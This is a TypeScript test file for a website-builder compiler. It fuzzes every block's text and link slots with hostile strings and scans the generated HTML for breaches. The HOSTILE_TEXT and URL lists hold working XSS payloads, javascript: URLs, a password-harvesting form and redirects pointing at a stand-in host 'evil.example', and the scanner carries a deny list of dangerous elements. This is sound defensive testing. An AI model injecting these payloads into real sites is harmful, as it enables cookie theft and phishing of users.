import {
  type Block,
  type BlockDefinition,
  type ProjectSpec,
  type ScalarSlotDefinition,
  type SlotItem,
  type Slots,
} from "@delegate/studio";
import { describe, expect, it } from "vitest";

import { KIT_CATALOGUE } from "./catalogue";
import { compileProject } from "./compile";
import { createKitScaffolder } from "./index";
import { datasetFor, PROJECT_ID, SALES_TABLE, tablesFor } from "./testing/fixtures";
import { galleryBaseSpec } from "./testing/gallery";

function present<T>(value: T | undefined): T {
  if (value === undefined) throw new Error("missing fixture");
  return value;
}

const ZW = String.fromCodePoint(0x200b);
const RLO = String.fromCodePoint(0x202e);
const NUL = String.fromCodePoint(0);

export const HOSTILE_TEXT: readonly string[] = [
  "<script>alert(1)</script>",
  '"><img src=x onerror=alert(1)>',
  "'onmouseover='alert(1)' x='",
  "</textarea></title></style></template></code></pre><script>alert(1)</script>",
  "&lt;script&gt;alert(1)&lt;/script&gt;",
  "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
  "javascript:alert(document.cookie)",
  '<a href="javascript:alert(1)">click</a>',
  "<iframe src=//evil.example></iframe>",
  "<form action=https://evil.example><input type=password name=p></form>",
  "<base href=//evil.example/>",
  "<object data=//evil.example></object><embed src=//evil.example>",
  "<style>body{display:none}</style>",
  '<div style="background:url(//evil.example/x)">x</div>',
  `ad${ZW}min${RLO}gnp.exe`,
  "{{constructor.constructor('alert(1)')()}}",
  "--><script>alert(1)</script><!--",
  "]]><script>alert(1)</script>",
  "<svg onload=alert(1)>",
  `${NUL}<script>alert(1)</script>`,
  "[click](javascript:alert(1)) ![x](https://evil.example/x.png)",
  "data:text/html,<script>alert(1)</script>",
  '<meta http-equiv="refresh" content="0;url=//evil.example">',
  "`${alert(1)}`",
  '" data-kit-link="external" href="https://evil.example',
];

const TAG = /<\s*\/?\s*([a-zA-Z][\w-]*)((?:[^>"']|"[^"]*"|'[^']*')*)>/g;
const ATTRIBUTE = /\s([^\s=/>]+)(?:\s*=\s*("([^"]*)"|'([^']*)'|[^\s>]+))?/g;

export interface OutputBreach {
  file: string;
  problem: string;
}

export function scanOutput(
  files: readonly { path: string; content: string }[],
  allowedHrefs: ReadonlySet<string>,
): OutputBreach[] {
  const breaches: OutputBreach[] = [];
  for (const file of files.filter((candidate) => candidate.path.endsWith(".html"))) {
    const html = file.content;
    let scripts = 0;
    for (const match of html.matchAll(TAG)) {
      const name = (match[1] ?? "").toLowerCase();
      const attributes = [...(match[2] ?? "").matchAll(ATTRIBUTE)].map((attribute) => ({
        name: (attribute[1] ?? "").toLowerCase(),
        value: attribute[3] ?? attribute[4] ?? attribute[2] ?? "",
      }));
      const add = (problem: string) =>
        breaches.push({ file: file.path, problem: `${problem}: ${match[0].slice(0, 120)}` });
      if (
        [
          "iframe",
          "object",
          "embed",
          "base",
          "frame",
          "frameset",
          "applet",
          "style",
          "link",
        ].includes(name) &&
        !(name === "link" && attributes.some((a) => a.name === "rel" && a.value === "stylesheet"))
      )
        add(`forbidden element ${name}`);
      if (name === "script" && !match[0].startsWith("</")) {
        scripts += 1;
        const src = attributes.find((attribute) => attribute.name === "src")?.value ?? "";
        if (!/^(?:\.\.\/)?assets\/kit\.js$/.test(src)) add("script other than the kit runtime");
      }
      if (name === "meta" && attributes.some((attribute) => attribute.name === "http-equiv"))
        add("meta refresh");
      if (
        name === "form" &&
        attributes.some(
          (attribute) => attribute.name === "action" || attribute.name === "formaction",
        )
      )
        add("form action");
      for (const attribute of attributes) {
        if (attribute.name.startsWith("on")) add("event handler attribute");
        if (attribute.name === "style") add("style attribute");
        if (attribute.name === "formaction" || attribute.name === "srcdoc")
          add(`${attribute.name} attribute`);
        if (attribute.name === "href" || attribute.name === "src" || attribute.name === "action") {
          const value = attribute.value
            .replace(/&amp;/g, "&")
            .replace(/&#61;/g, "=")
            .replace(/&#39;/g, "'")
            .replace(/&quot;/g, '"');
          const relative =
            /^(?:\.\.\/)?(?:[a-z0-9-]+\/)?(?:index\.html|assets\/kit\.(?:css|js))(?:#[a-z][a-z0-9-]*)?$/.test(
              value,
            ) || /^#[a-z][a-z0-9_-]*$/.test(value);
          if (!relative && !allowedHrefs.has(value))
            add(`URL outside the link registry (${value.slice(0, 60)})`);
        }
      }
    }
    if (scripts !== 1)
      breaches.push({ file: file.path, problem: `${String(scripts)} script elements` });
    const withoutScriptTag = html.replace(
      /<script src="(?:\.\.\/)?assets\/kit\.js" defer><\/script>/,
      "",
    );
    if (/<script/i.test(withoutScriptTag))
      breaches.push({ file: file.path, problem: "script text outside the kit tag" });
  }
  return breaches;
}

function slotDefinitions(definition: BlockDefinition): ScalarSlotDefinition[] {
  return definition.slots.flatMap((slot) => (slot.kind === "list" ? slot.item : [slot]));
}

function fill(definition: BlockDefinition, slots: Slots, hostile: string): Slots {
  const next: Slots = { ...slots };
  const clipText = (scalar: ScalarSlotDefinition) =>
    Array.from(hostile)
      .slice(0, scalar.maxChars ?? 160)
      .join("");
  for (const slot of definition.slots) {
    if (slot.kind === "list") {
      const current = Array.isArray(next[slot.name]) ? (next[slot.name] as SlotItem[]) : [];
      const items = current.length > 0 ? current : slot.minItems > 0 ? [{}] : [];
      next[slot.name] = items.map((item) => {
        const copy: SlotItem = { ...item };
        for (const field of slot.item)
          if (field.kind === "text" || field.kind === "longtext")
            copy[field.name] = clipText(field);
        return copy;
      });
    } else if (
      (slot.kind === "text" || slot.kind === "longtext") &&
      !(definition.type === "summary" && slot.name === "expression")
    )
      next[slot.name] = clipText(slot);
  }
  if (definition.type === "summary")
    next.items = [{ label: Array.from(hostile).slice(0, 60).join(""), expression: "count()" }];
  return next;
}

describe("escaping fuzz", () => {
  const dataset = datasetFor(SALES_TABLE);
  const tables = tablesFor([[dataset, SALES_TABLE]]);
  const scaffolder = createKitScaffolder();
  const brief = scaffolder.scaffold({
    projectId: PROJECT_ID,
    brief: "A landing page for my dog-walking business",
  }).brief;

  function hostileSpec(definition: BlockDefinition, hostile: string): ProjectSpec {
    const base = {
      ...galleryBaseSpec("paper"),
      archetype: definition.archetypes[0] ?? "landing",
    } satisfies ProjectSpec;
    const withPage: ProjectSpec = {
      ...base,
      pages: [
        {
          id: "home",
          path: "/",
          title: hostile.slice(0, 80) || "Home",
          showInNav: true,
          blocks: [],
        },
        { id: "about", path: "/about", title: "About", showInNav: true, blocks: [] },
      ],
    };
    const block = scaffolder.defaultBlock({
      spec: withPage,
      brief,
      type: definition.type,
      blockId: "target",
    });
    if (block === null) throw new Error(`no default for ${definition.type}`);
    const hostileBlock: Block = { ...block, slots: fill(definition, block.slots, hostile) };
    return {
      ...withPage,
      name: hostile.slice(0, 80) || "x",
      collections: withPage.collections.map((collection) => ({
        ...collection,
        name: hostile.slice(0, 60) || "x",
        fields: collection.fields.map((field) => ({
          ...field,
          label: hostile.slice(0, 60) || "x",
        })),
        seed: collection.seed.map((row) =>
          Object.fromEntries(
            Object.entries(row).map(([key, value]) => [
              key,
              typeof value === "string" &&
              !/^\d{4}-/.test(value) &&
              !collection.fields.find((field) => field.id === key)?.options
                ? hostile.slice(0, 200)
                : value,
            ]),
          ),
        ),
      })),
      pages: withPage.pages.map((page) =>
        page.id === "home" ? { ...page, blocks: [hostileBlock] } : page,
      ),
    };
  }

  it(
    "keeps every hostile string in every text slot of every block as escaped text",
    { timeout: 60_000 },
    () => {
      let compiled = 0;
      for (const definition of KIT_CATALOGUE.blocks)
        for (const hostile of HOSTILE_TEXT) {
          const spec = hostileSpec(definition, hostile);
          const result = compileProject(spec, "export", { datasets: tables });
          expect(
            result.ok,
            `${definition.type}: ${result.ok ? "" : JSON.stringify(result.issues).slice(0, 300)}`,
          ).toBe(true);
          if (!result.ok) continue;
          compiled += 1;
          expect(scanOutput(result.files, new Set()), `${definition.type} with ${hostile}`).toEqual(
            [],
          );
          for (const file of result.files.filter((candidate) => candidate.path.endsWith(".html"))) {
            expect(file.content).not.toContain("<img");
            expect(file.content).not.toContain("<svg onload");
            expect(file.content).not.toMatch(/href="javascript:/i);
          }
          const css = result.files.find((file) => file.path === "assets/kit.css")?.content ?? "";
          expect(css).not.toContain("evil.example");
        }
      expect(compiled).toBe(KIT_CATALOGUE.blocks.length * HOSTILE_TEXT.length);
    },
  );

  it("refuses hostile URLs in every link slot instead of rendering them", () => {
    const urls = [
      "javascript:alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "//evil.example/x",
      "http://evil.example",
      "https://user:pass@evil.example",
      "https://127.0.0.1/",
      "vbscript:x",
      " javascript:alert(1)",
      "https://evil.example/\u0000",
    ];
    for (const definition of KIT_CATALOGUE.blocks)
      for (const slot of slotDefinitions(definition).filter(
        (candidate) => candidate.kind === "link",
      ))
        for (const url of urls) {
          const spec = hostileSpec(definition, "Safe words");
          const page = present(spec.pages[0]);
          const block = present(page.blocks[0]);
          const listed = definition.slots.find(
            (candidate) => candidate.kind === "list" && candidate.item.includes(slot),
          );
          const slots: Slots =
            listed === undefined
              ? { ...block.slots, [slot.name]: url }
              : {
                  ...block.slots,
                  [listed.name]: [
                    {
                      ...Object.fromEntries(
                        listed.kind === "list"
                          ? listed.item
                              .filter((field) => field.required)
                              .map((field) => [
                                field.name,
                                field.kind === "link"
                                  ? "#top"
                                  : field.kind === "enum"
                                    ? (field.options?.[0] ?? "x")
                                    : field.kind === "boolean"
                                      ? true
                                      : "Words",
                              ])
                          : [],
                      ),
                      [slot.name]: url,
                    },
                  ],
                };
          const result = compileProject(
            {
              ...spec,
              pages: spec.pages.map((candidate) =>
                candidate.id === "home" ? { ...page, blocks: [{ ...block, slots }] } : candidate,
              ),
            },
            "preview",
            { datasets: tables },
          );
          expect(result.ok, `${definition.type}.${slot.name} = ${url}`).toBe(false);
          if (!result.ok)
            expect(
              result.issues.some((issue) => issue.code === "link_not_allowed"),
              `${definition.type}.${slot.name}`,
            ).toBe(true);
        }
  });

  it("renders valid external links with rel noopener noreferrer and routes them through the bridge", () => {
    const definition = present(
      KIT_CATALOGUE.blocks.find((candidate) => candidate.type === "cta-band"),
    );
    const spec = hostileSpec(definition, "Book now");
    const page = present(spec.pages[0]);
    const block = present(page.blocks[0]);
    const result = compileProject(
      {
        ...spec,
        pages: spec.pages.map((candidate) =>
          candidate.id === "home"
            ? {
                ...page,
                blocks: [
                  {
                    ...block,
                    slots: { ...block.slots, ctaHref: "https://example.com/book?a=1&b=2" },
                  },
                ],
              }
            : candidate,
        ),
      },
      "preview",
      { datasets: tables },
    );
    if (!result.ok) throw new Error(JSON.stringify(result.issues));
    const html = result.files.find((file) => file.path === "index.html")?.content ?? "";
    expect(html).toContain(
      'href="https://example.com/book?a&#61;1&amp;b&#61;2" rel="noopener noreferrer" data-kit-link="external"',
    );
    expect(scanOutput(result.files, new Set(["https://example.com/book?a=1&b=2"]))).toEqual([]);
  });

  it("the scanner itself notices a breach", () => {
    const files = [
      {
        path: "index.html",
        content:
          '<script src="assets/kit.js" defer></script><img src=x onerror=alert(1)><a href="javascript:x">x</a><script>x</script>',
      },
    ];
    const problems = scanOutput(files, new Set()).map((breach) => breach.problem.split(":")[0]);
    expect(problems).toEqual(
      expect.arrayContaining([
        "event handler attribute",
        "URL outside the link registry (javascript",
        "script other than the kit runtime",
      ]),
    );
  });
});
